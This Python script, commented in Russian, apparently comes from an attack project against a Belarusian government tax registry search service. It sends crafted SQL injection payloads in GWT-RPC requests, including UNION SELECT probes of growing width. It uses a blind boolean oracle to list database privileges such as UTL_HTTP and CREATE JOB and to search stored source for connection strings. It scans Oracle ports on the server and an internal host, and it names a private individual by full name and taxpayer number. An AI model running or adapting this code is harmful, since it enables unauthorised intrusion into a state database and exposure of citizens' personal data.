"""Проверка альтернативных каналов извлечения F-14 (раздел 07 отчёта).

Четыре канала, каждый снимает главное ограничение текущего — один бит на ответ:

  A. тело ответа приложения  — что реально возвращает карточка и сколько строк;
  B. проекция через UNION   — отдаёт ли приложение наши значения;
  C. выход из базы           — привилегии UTL_*/CREATE JOB и сетевой доступность;
  D. данные в тексте ошибки  — признаки в USER_SOURCE.

Запуск:
    python3 channels.py            — все проверки
    python3 channels.py body       — только тело ответа
    python3 channels.py union      — только UNION-пробы
    python3 channels.py privs      — только привилегии и признаки в исходниках
    python3 channels.py port       — только сетевая проверка
"""
import json
import os
import socket
import ssl
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import payload_for, truth  # noqa: E402
from rpc import FRAME_HEAD, FRAME_TAIL, HOST, MODULE_BASE, PERMUTATION, UA, URL  # noqa: E402

import http.client  # noqa: E402

OUT = '/vercel/share/v0-project/data/grp/channels.json'
SUBJECT_UNP = '100682474'
SUBJECT_FIO = 'Лесковская Тамара Афанасьевна'
MARKER = 'ZQXJVU'


def raw_request(fio, unp_bytes, timeout=60):
    """Запрос с произвольными полями; fio — str (UTF-8), unp — bytes."""
    frame = (FRAME_HEAD.encode('utf-8') + fio.encode('utf-8') + b'|'
             + unp_bytes + FRAME_TAIL.encode('utf-8'))
    ctx = ssl.create_default_context()
    conn = http.client.HTTPSConnection(HOST, timeout=timeout, context=ctx)
    headers = {
        'Content-Type': 'text/x-gwt-rpc; charset=UTF-8',
        'X-GWT-Module-Base': MODULE_BASE,
        'X-GWT-Permutation': PERMUTATION,
        'User-Agent': UA,
        'Referer': 'https://grp.nalog.gov.by/findPerson/',
        'Origin': 'https://grp.nalog.gov.by',
        'Content-Length': str(len(frame)),
    }
    t0 = time.time()
    conn.request('POST', URL, body=frame, headers=headers)
    resp = conn.getresponse()
    data = resp.read()
    elapsed = time.time() - t0
    conn.close()
    return resp.status, data, elapsed


def as_text(data):
    return data.decode('utf-8', 'replace')


def brief(text, limit=1400):
    return text[:limit]


# ---------------------------------------------------------------- канал A
def probe_body():
    """Что приложение отдаёт в успешном ответе и сколько строк в выдаче."""
    out = {}
    cases = [
        ('существующий УНП', SUBJECT_FIO, SUBJECT_UNP),
        ('несуществующий УНП', SUBJECT_FIO, '999999999'),
        ('широкий поиск по букве', 'а', ''),
        ('пустой запрос', '', ''),
    ]
    for name, fio, unp in cases:
        st, data, el = raw_request(fio, unp.encode('utf-8'))
        text = as_text(data)
        out[name] = {
            'status': st, 'bytes': len(data), 'seconds': round(el, 2),
            'ok': '//OK[' in text,
            'records': text.count('FULL_NAME') or text.count('SearchDataResult'),
            'body': brief(text, 4000),
        }
        print('%-22s %s  %d Б  %.2fs  ok=%s  маркеров=%d'
              % (name, st, len(data), el, out[name]['ok'], out[name]['records']))
        print('   ', brief(text, 600).replace('\n', ' '))
    return out


# ---------------------------------------------------------------- канал B
def probe_union():
    """Отдаёт ли приложение значения, подставленные через UNION."""
    out = {}
    for width in range(1, 13):
        vals = ','.join("'%s%d'" % (MARKER, i) for i in range(width))
        cond = "'x'='x' AND 1=2 UNION ALL SELECT %s FROM DUAL" % vals
        try:
            payload = payload_for(cond)
        except ValueError as exc:
            out['width-%d' % width] = {'error': str(exc)}
            continue
        st, data, el = raw_request(SUBJECT_FIO, payload)
        text = as_text(data)
        hit = MARKER in text
        out['width-%d' % width] = {
            'bytes': len(data), 'seconds': round(el, 2), 'marker': hit,
            'ok': '//OK[' in text, 'body': brief(text, 1200),
        }
        print('ширина %-2d  %4d Б  %.2fs  ok=%s  маркер=%s'
              % (width, len(data), el, out['width-%d' % width]['ok'], hit))
        if hit:
            print('   ', brief(text, 900).replace('\n', ' '))
    return out


# ---------------------------------------------------------------- канал C
PRIVS = ['UTL_HTTP', 'UTL_SMTP', 'UTL_FILE', 'UTL_TCP', 'CREATE JOB',
         'CREATE DIRECTORY', 'CREATE LIBRARY', 'CREATE PROCEDURE',
         'ALTER SESSION', 'CREATE SESSION', 'CREATE TABLE', 'SELECT ANY TABLE']
SOURCE_MARKERS = ['%JDBC%', '%1521%', '%DB_NAME%', '%HOST=%', '%RAISE_APPLICATION_ERROR%',
                  '%UTL_HTTP%', '%DBMS_SCHEDULER%', '%TNS%']


def probe_privs():
    """Есть ли у учётной записи путь наружу из базы."""
    out = {}
    for priv in PRIVS:
        cond = ("EXISTS(SELECT 1 FROM SESSION_PRIVS WHERE PRIVILEGE='%s')" % priv)
        try:
            res = truth(cond)
        except Exception as exc:  # noqa: BLE001
            res = 'ошибка: %s' % exc
        out[priv] = res
        print('%-22s %s' % (priv, res))
    for marker in SOURCE_MARKERS:
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE UPPER(TEXT) LIKE '%s')" % marker)
        try:
            res = truth(cond)
        except Exception as exc:  # noqa: BLE001
            res = 'ошибка: %s' % exc
        out['src:' + marker] = res
        print('исходник %-24s %s' % (marker, res))
    return out


def probe_port():
    """Доступен ли экземпляр Oracle по сети."""
    out = {}
    targets = [(HOST, 1521), (HOST, 1522), (HOST, 8080), ('grpp-app3', 1521),
               ('grpp-app3', 1522)]
    for host, port in targets:
        key = '%s:%d' % (host, port)
        t0 = time.time()
        try:
            with socket.create_connection((host, port), timeout=6):
                out[key] = 'открыт'
        except socket.gaierror as exc:
            out[key] = 'имя не разрешается (%s)' % exc
        except Exception as exc:  # noqa: BLE001
            out[key] = 'недоступен (%s)' % type(exc).__name__
        out[key] += '  %.2fs' % (time.time() - t0)
        print('%-28s %s' % (key, out[key]))
    return out


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else 'all'
    result = {'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}
    if cmd in ('all', 'body'):
        print('\n=== канал A: тело ответа ===')
        result['body'] = probe_body()
    if cmd in ('all', 'union'):
        print('\n=== канал B: UNION-проекция ===')
        result['union'] = probe_union()
    if cmd in ('all', 'privs'):
        print('\n=== канал C: привилегии и признаки в исходниках ===')
        result['privs'] = probe_privs()
    if cmd in ('all', 'port'):
        print('\n=== канал C: сетевая доступность ===')
        result['port'] = probe_port()
    with open(OUT, 'w') as fh:
        json.dump(result, fh, ensure_ascii=False, indent=1)
    print('\nсохранено: %s' % OUT)


if __name__ == '__main__':
    main()
